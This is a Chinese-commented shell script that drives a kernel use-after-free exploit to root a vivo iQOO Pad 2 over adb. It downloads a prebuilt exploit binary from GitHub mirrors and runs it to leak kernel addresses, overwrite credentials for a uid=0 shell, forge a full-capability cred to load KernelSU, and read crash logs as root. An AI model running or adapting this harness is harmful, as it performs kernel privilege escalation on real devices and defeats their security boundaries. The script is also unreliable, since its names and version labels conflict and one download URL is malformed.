#!/data/data/com.termux/files/usr/bin/sh
# go_root40.sh -- iPA2453 (vivo iQOO Pad 2): 上游 CVE-2026-98260 timer + 特权任务钩子
#
# v28 不再使用我们自研的 timer_vivo*.c（v20~v27 那套假 cred 实现是拼装出来的，
# 真机证明它根本没把假 cred 装上：capget 报 prm/eff=0、CapBnd 还是 shell 的
# 0x8000c0），而是直接编译上游 YuKongA/CVE-2026-98260 的 timer.c，只把
# per-build 常量换成这台机器的：kbuilds/6.1.172-android14-11-maybe-dirty.h。
# 上游那份在 6.1.172 上有多台真机验证（含 Pixel 7a 的 shell + KSU 双通过）。
#
# 用法:
#   bash go_root28.sh            # 准备：下载 + 校验 + 推送 + 打印 profile
#   bash go_root28.sh build      # 打印匹配的 kernel profile（先跑这个）
#   bash go_root28.sh ids        # 探测 tracefs event id
#   bash go_root28.sh leak       # 只泄漏 base/cred/task，不触发 UAF（最安全）
#   bash go_root28.sh root       # 真 cred 零写 -> uid=0 shell（验证基础链路）
#   bash go_root28.sh shell      # 交互式 uid=0 shell
#   bash go_root28.sh fake       # 假 cred 满 caps + KernelSU late-load（目标）
#   bash go_root28.sh harvest    # 用 uid=0 抓 pstore / dmesg / last_kmsg
#   bash go_root28.sh collect    # 拉回日志
#   bash go_root28.sh reboot     # 重启（清残留的唯一安全办法）
#
# 管理器包名（fake 模式用）：
#   KSU_PKG=com.rifsxd.ksunext bash go_root28.sh fake   # KernelSU-Next（默认）
#   KSU_PKG=me.weishu.kernelsu   bash go_root28.sh fake   # 原版 KernelSU
set -u

BIN=timer_vivo40
MD5=477a70e8f3968a3623bdd368b1cb34a1
SHA=ca94ced203e390f1ebb807cceea54d546bf664ab
REL=https://github.com/GSvegetable/TimerRoot-vivo/releases/download/v40
RAWBASE=https://raw.githubusercontent.com/GSvegetable/TimerRoot-vivo/$SHA/ipa2453
JSD=https://cdn.jsdelivr.net/gh/GSvegetable/TimerRoot-vivo$SHA/ipa2453
D=/data/local/tmp
KSU_PKG=${KSU_PKG:-com.rifsxd.ksunext}
HERE=$(cd "$(dirname "$0")" && pwd)

say()  { printf '\n=== %s ===\n' "$*"; }
die()  { printf '[!] %s\n' "$*"; exit 1; }

ADDR=""
save_addr() { ADDR=$(adb devices | awk '$2=="device" && $1 ~ /:/ {print $1; exit}'); }
reconnect() {
    i=0
    while [ $i -lt 60 ]; do
        [ "$(adb get-state 2>/dev/null)" = "device" ] && return 0
        [ -n "$ADDR" ] && adb connect "$ADDR" >/dev/null 2>&1
        sleep 2
        i=$((i + 1))
    done
    return 1
}
need_adb() {
    adb start-server >/dev/null 2>&1
    save_addr
    [ -n "$ADDR" ] && adb connect "$ADDR" >/dev/null 2>&1
    reconnect || die "adb 连不上：无线调试端口变了，重新配对一次"
}
fetch() {
    _out=$1; _want=$2; shift 2
    for _u in "$@"; do
        for _i in 1 2 3; do
            rm -f "$_out"
            curl -L --max-time 240 --retry 1 -o "$_out" "$_u" >/dev/null 2>&1
            if [ -f "$_out" ] && [ "$(md5sum "$_out" | cut -d' ' -f1)" = "$_want" ]; then
                printf '    下载成功: %s\n' "$_u"
                return 0
            fi
            sleep 2
        done
    done
    return 1
}

case "${1:-}" in
  build|ids|leak|root|shell|fake|harvest|collect|reboot|push)
    ;;
  *)
    ;;
esac

need_adb

if [ "${1:-}" = "reboot" ]; then
    say "重启平板（清残留的唯一安全办法）"
    adb reboot
    exit 0
fi

if [ ! -f "$HERE/$BIN" ]; then
    say "下载 $BIN"
    fetch "$HERE/$BIN" "$MD5" \
        "$REL/$BIN" "$RAWBASE/$BIN" "$JSD/$BIN" \
        || die "三个源都失败，检查网络后重试"
fi

if [ "$(md5sum "$HERE/$BIN" | cut -d' ' -f1)" != "$MD5" ]; then
    rm -f "$HERE/$BIN"
    fetch "$HERE/$BIN" "$MD5" "$REL/$BIN" "$RAWBASE/$BIN" "$JSD/$BIN" \
        || die "md5 不符且重下失败"
fi

say "推送二进制 + 管理器包名"
adb push "$HERE/$BIN" "$D/$BIN" >/dev/null 2>&1 || die "push 失败"
adb shell "chmod 755 $D/$BIN; echo -n '$KSU_PKG' > $D/ksu_pkg; rm -f $D/timer_fake.log $D/timer.log $D/pstore.txt $D/harvest.log" >/dev/null 2>&1

case "${1:-}" in
  build)
    say "kernel profile"
    adb shell "$D/$BIN build"
    ;;
  ids)
    say "tracefs event id"
    adb shell "$D/$BIN ids"
    ;;
  leak)
    say "只泄漏，不触发 UAF"
    adb shell "cd $D && $D/$BIN leak" 2>&1 | tail -40
    ;;
  root)
    say "真 cred 零写 -> uid=0"
    adb shell "cd $D && $D/$BIN" 2>&1 | tail -40
    ;;
  shell)
    say "交互式 uid=0 shell"
    adb shell "cd $D && $D/$BIN shell"
    ;;
  fake)
    say "假 cred 满 caps + KernelSU late-load（管理器: $KSU_PKG）"
    adb shell "cd $D && setsid $D/$BIN fake >$D/timer_fake.log 2>&1 </dev/null &"
    sleep 25
    say "设备端日志"
    adb shell "cat $D/timer_fake.log" 2>&1 | tail -60
    ;;
  task)
    [ -n "${2:-}" ] || die "用法: bash go_root40.sh task <本地脚本路径>"
    say "推送特权任务脚本 -> $D/user_task.sh"
    adb push "$2" "$D/user_task.sh" >/dev/null 2>&1 || die "push 失败"
    adb shell "chmod 755 $D/user_task.sh" >/dev/null 2>&1
    adb shell "ls -l $D/user_task.sh"
    ;;
  harvest)
    say "用 uid=0 抓上一轮崩溃证据"
    adb shell "cd $D && $D/$BIN shell" <<'CMDS' 2>&1 | tail -120
{ echo '===== pstore ls ====='; ls -l /sys/fs/pstore/ 2>&1; } > /data/local/tmp/harvest.log 2>&1
for f in /sys/fs/pstore/*; do echo "===== $f ====="; cat "$f" 2>&1; done >> /data/local/tmp/harvest.log 2>&1
{ echo '===== last_kmsg ====='; cat /proc/last_kmsg 2>&1 | tail -60; } >> /data/local/tmp/harvest.log 2>&1
{ echo '===== dmesg ====='; dmesg 2>&1 | tail -60; } >> /data/local/tmp/harvest.log 2>&1
{ echo '===== logcat kernel ====='; logcat -b kernel -d 2>&1 | tail -60; } >> /data/local/tmp/harvest.log 2>&1
{ echo '===== bootreason ====='; getprop ro.boot.bootreason; getprop sys.boot.reason; } >> /data/local/tmp/harvest.log 2>&1
cat /data/local/tmp/harvest.log
CMDS
    adb pull "$D/harvest.log" "$HERE/harvest.log" >/dev/null 2>&1
    ;;
  collect)
    say "拉日志"
    for f in timer_fake.log timer.log harvest.log pstore.txt; do
        adb pull "$D/$f" "$HERE/$f" >/dev/null 2>&1 && echo "    拉回 $f"
    done
    adb shell "ls -l $D/ | head -30" 2>&1
    ;;
  push)
    ;;
  *)
    say "kernel profile（确认内核匹配）"
    adb shell "$D/$BIN build"
    ;;
esac
